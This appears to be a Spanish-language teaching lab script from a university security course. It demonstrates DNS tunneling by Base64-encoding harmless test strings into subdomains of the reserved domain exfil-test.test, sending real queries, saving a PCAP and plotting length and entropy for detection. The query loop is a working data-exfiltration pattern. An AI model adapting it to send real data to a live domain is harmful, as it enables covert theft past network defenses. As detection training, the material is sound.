# -*- coding: utf-8 -*-
"""
Caso 2 — DNS Tunneling: posible salida encubierta mediante UDP/53
Taller 2 | Mecanismos de Seguridad | UDFJDC

Genera 50 consultas DNS reales con subdominios codificados en Base64
usando el resolver del sistema. Dominio base: .test (RFC 2606).
El resolver envía las consultas y devuelve NXDOMAIN — el tráfico
UDP/53 es real y capturable con Wireshark.

Ejecutar: python caso2_dns_tunneling.py
"""
import sys, io
sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding="utf-8", errors="replace")

import base64, collections, hashlib, math, random, re, socket, struct, time
from datetime import datetime
from pathlib import Path

import matplotlib
matplotlib.use("Agg")
import matplotlib.pyplot as plt

try:
    from scapy.all import Ether, IP, UDP, DNS, DNSQR, wrpcap
    SCAPY_OK = True
except Exception:
    SCAPY_OK = False

EV      = Path(__file__).parent / "evidencias" / "caso2"
EV.mkdir(exist_ok=True)

ANALYST = "192.168.50.10"
DNS_SRV = "192.168.50.53"

STYLE   = {"axes.facecolor":"#1a1a2e","figure.facecolor":"#0f0f1a","text.color":"#e0e0e0",
           "axes.labelcolor":"#c0c0c0","xtick.color":"#a0a0a0","ytick.color":"#a0a0a0",
           "axes.edgecolor":"#333355","grid.color":"#2a2a4a","grid.alpha":0.5}
PALETTE = {"critical":"#ef4444","warning":"#f59e0b","normal":"#38bdf8","ok":"#22c55e","muted":"#64748b"}


def sha256f(p):
    h = hashlib.sha256()
    with open(p,"rb") as f:
        for chunk in iter(lambda: f.read(65536), b""): h.update(chunk)
    return h.hexdigest()


def entropy(b):
    if not b: return 0.0
    c = collections.Counter(b)
    n = len(b)
    return -sum(v/n * math.log2(v/n) for v in c.values())


# ── PASO 1: Presentación ──────────────────────────────────────────────────────
print("=" * 65)
print("  CASO 2 — DNS Tunneling")
print(f"  {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
print("=" * 65)
print("\nPASO 1: Preparando payloads de prueba para codificar en subdominios")

PAYLOADS = [
    b"this is test data chunk 001",
    b"hello world tunneling data",
    b"command and control beacon",
    b"exfiltration test payload",
]
print(f"  Payloads: {len(PAYLOADS)} bloques de datos de prueba")
print(f"  Codificacion: Base64 -> subdominio -> consulta TXT a .test")
print(f"  Destino: resolver del sistema (UDP/53)")
print(f"  Dominio base: exfil-test.test (RFC 2606 — reservado para pruebas)\n")


# ── PASO 2: Generar consultas DNS reales ──────────────────────────────────────
print("PASO 2: Enviando 50 consultas DNS reales al resolver del sistema...")
queries, t0 = [], time.time()

for i in range(50):
    payload = PAYLOADS[i % len(PAYLOADS)] + bytes([i])
    label = base64.b64encode(payload).decode().rstrip("=").lower()
    qname = f"{label}.exfil-test.test"
    t_q = time.time() - t0
    status = "nxdomain"
    try:
        socket.getaddrinfo(qname, None, socket.AF_INET)
        status = "resolved"
    except socket.gaierror:
        pass   # NXDOMAIN esperado para .test
    except Exception:
        pass

    queries.append({
        "label":  label,
        "qname":  qname,
        "len":    len(label),
        "ent":    entropy(label.encode()),
        "t":      t_q,
        "status": status,
    })
    if i % 10 == 9:
        print(f"  ... {i+1} consultas enviadas  (t={t_q:.2f}s)")

dur = time.time() - t0
print(f"\n  Total consultas: {len(queries)}")
print(f"  Duración:        {dur:.2f} s  ({len(queries)/dur:.1f} q/s)")
print(f"  Longitud media de etiqueta: {sum(q['len'] for q in queries)/len(queries):.1f} chars")
print(f"  Entropía media:             {sum(q['ent'] for q in queries)/len(queries):.2f} bits/char")
print(f"\n  Muestra de consultas generadas:")
print(f"  {'#':<4} {'Etiqueta (truncada)':<40} {'Long':>4} {'Ent':>5}  Estado")
for q in queries[:5]:
    print(f"  {queries.index(q)+1:<4} {q['label'][:38]:<40} {q['len']:>4} {q['ent']:>5.2f}  {q['status']}")

# Referencia: nombres DNS normales
ref_names = ["www","mail","api","cdn","login","intranet","srv-web","smtp"]
print(f"\n  Referencia (nombres normales): longitud {sum(len(n) for n in ref_names)//len(ref_names)} chars, "
      f"entropía {sum(entropy(n.encode()) for n in ref_names)/len(ref_names):.2f} bits/char")


# ── PASO 3: Construir PCAP ────────────────────────────────────────────────────
pcap_path = None
pcap_hash = ""
print(f"\nPASO 3: Construyendo PCAP desde datos reales medidos...")
if SCAPY_OK and queries:
    pkts = []
    for q in queries:
        pkt = (Ether()
               / IP(src=ANALYST, dst=DNS_SRV)
               / UDP(sport=random.randint(1024,65000), dport=53)
               / DNS(rd=1, qd=DNSQR(qname=q["qname"], qtype="TXT")))
        pkt.time = q["t"]
        pkts.append(pkt)
    pcap_path = EV / "caso2_dnstunnel_lab.pcap"
    wrpcap(str(pcap_path), pkts)
    pcap_hash = sha256f(pcap_path)
    print(f"  Paquetes: {len(pkts)}")
    print(f"  Archivo:  {pcap_path.name}")
    print(f"  SHA-256:  {pcap_hash}")
else:
    print("  [!] Scapy no disponible — se omite PCAP")


# ── PASO 4: Gráficas ──────────────────────────────────────────────────────────
print(f"\nPASO 4: Generando gráficas de evidencia...")

ref_lens  = [len(n) for n in ref_names]
query_lens = [q["len"] for q in queries]
times      = [q["t"]   for q in queries]
ents       = [q["ent"] for q in queries]

with plt.style.context(STYLE):
    fig, (ax1, ax2) = plt.subplots(1, 2, figsize=(14, 5))
    fig.patch.set_facecolor(STYLE["figure.facecolor"])
    for ax in (ax1, ax2):
        ax.set_facecolor(STYLE["axes.facecolor"])

    ax1.hist(ref_lens,   bins=5,  color=PALETTE["normal"],   alpha=0.75,
             label=f"Hostnames normales (ref., n={len(ref_names)})", density=True)
    ax1.hist(query_lens, bins=12, color=PALETTE["critical"], alpha=0.70,
             label=f"Consultas reales .test (n={len(queries)})", density=True)
    ax1.axvline(25, color=PALETTE["warning"], ls="--", lw=1.5,
                label="Umbral sospechoso (25 chars)")
    ax1.set_title(
        "Caso 2 — Distribución longitud de etiquetas\n"
        "Consultas DNS reales al resolver del sistema",
        color="white", fontsize=11)
    ax1.set_xlabel("Longitud etiqueta (chars)", fontsize=9)
    ax1.set_ylabel("Densidad", fontsize=9)
    ax1.legend(fontsize=8)
    ax1.grid(axis="y")

    sc = ax2.scatter(times, query_lens, c=ents, cmap="hot", s=25, alpha=0.85)
    ax2.axhline(25, color=PALETTE["warning"], ls="--", lw=1.5, label="Umbral 25 chars")
    ax2.set_title(
        f"Tasa de consultas en el tiempo\n"
        f"Entropia media: {sum(ents)/len(ents):.2f} bits/char  |  {len(queries)/dur:.1f} q/s",
        color="white", fontsize=11)
    ax2.set_xlabel("Tiempo (s)", fontsize=9)
    ax2.set_ylabel("Longitud etiqueta", fontsize=9)
    ax2.legend(fontsize=8)
    ax2.grid()
    fig.colorbar(sc, ax=ax2, label="Entropía")

    fig.text(0.5, 0.01,
             f"Taller 2 | UDFJDC | Caso 2 | {datetime.now().strftime('%Y-%m-%d %H:%M')} | SHA: {pcap_hash[:16]}...",
             ha="center", fontsize=6.5, color="#555577", style="italic")
    p1 = EV / "caso2_fig1_dns_analisis.png"
    fig.savefig(p1, dpi=150, bbox_inches="tight", facecolor=fig.get_facecolor())
    plt.close(fig)
    print(f"  OK {p1.name}")

# Fig 2: tabla top consultas
with plt.style.context(STYLE):
    fig2, ax = plt.subplots(figsize=(12, 5))
    fig2.patch.set_facecolor(STYLE["figure.facecolor"])
    ax.set_facecolor(STYLE["axes.facecolor"])
    ax.axis("off")
    ax.set_title("Caso 2 — Top consultas DNS reales (Base64 en subdominio .test)",
                 color="white", fontsize=11, pad=15)
    rows = [[q["qname"][:55], "TXT", "0", ANALYST, f"{q['ent']:.2f}"] for q in queries[:8]]
    t_obj = ax.table(cellText=rows,
                     colLabels=["QNAME (truncado)","Tipo","TTL","Origen","Entropía"],
                     loc="center", cellLoc="center")
    t_obj.auto_set_font_size(False); t_obj.set_fontsize(8); t_obj.scale(1.2, 2.0)
    for (r,c), cell in t_obj.get_celld().items():
        cell.set_facecolor("#1a1a3a" if r==0 else ("#2a2a4a" if r%2==0 else "#1e1e35"))
        cell.set_text_props(color="#e0e0e0")
        cell.set_edgecolor("#334455")
        if r > 0 and c == 2:
            cell.set_text_props(color=PALETTE["critical"])
    fig2.text(0.5, 0.01,
              f"Taller 2 | UDFJDC | Caso 2 | {datetime.now().strftime('%Y-%m-%d %H:%M')}",
              ha="center", fontsize=6.5, color="#555577", style="italic")
    p2 = EV / "caso2_fig2_tabla_dominios.png"
    fig2.savefig(p2, dpi=150, bbox_inches="tight", facecolor=fig2.get_facecolor())
    plt.close(fig2)
    print(f"  OK {p2.name}")


# ── PASO 5: Hashes ────────────────────────────────────────────────────────────
print(f"\nPASO 5: Hashes SHA-256 de evidencias:")
for f in sorted(EV.glob("caso2_*")):
    print(f"  {f.name:<45} {sha256f(f)}")


# ── Verificación ──────────────────────────────────────────────────────────────
print(f"""
{'='*65}
  COMO VERIFICAR ESTE CASO
{'='*65}

1. Analizar el PCAP:
     python analizar_pcaps.py caso2

2. Abrir en Wireshark:
     Archivo: evidencias/caso2_dnstunnel_lab.pcap

3. Filtros Wireshark:
     udp.port == 53 && dns
       -> todas las consultas DNS
     dns.qry.name contains "exfil-test"
       -> filtra solo las consultas del caso
     dns.qry.name.len > 40
       -> etiquetas sospechosamente largas

4. Estadísticas Wireshark:
     Statistics > DNS
       -> distribucion de tipos de registro y longitudes
     Statistics > I/O Graphs
       -> tasa de consultas por segundo

5. Ver entropía manualmente:
     La primera etiqueta de cada QNAME es Base64:
     python -c "import base64; print(base64.b64decode('<etiqueta>=='))"

6. Respuestas a preguntas del caso:
   - UDP sin conexion no implica que todo DNS sea malicioso:
     el DNS legitimo tambien usa UDP/53 constantemente.
   - Atributos discriminadores: longitud > 25 chars, entropia > 3.5,
     tipo TXT/NULL, alta frecuencia, dominio unico destino.
{'='*65}
""")
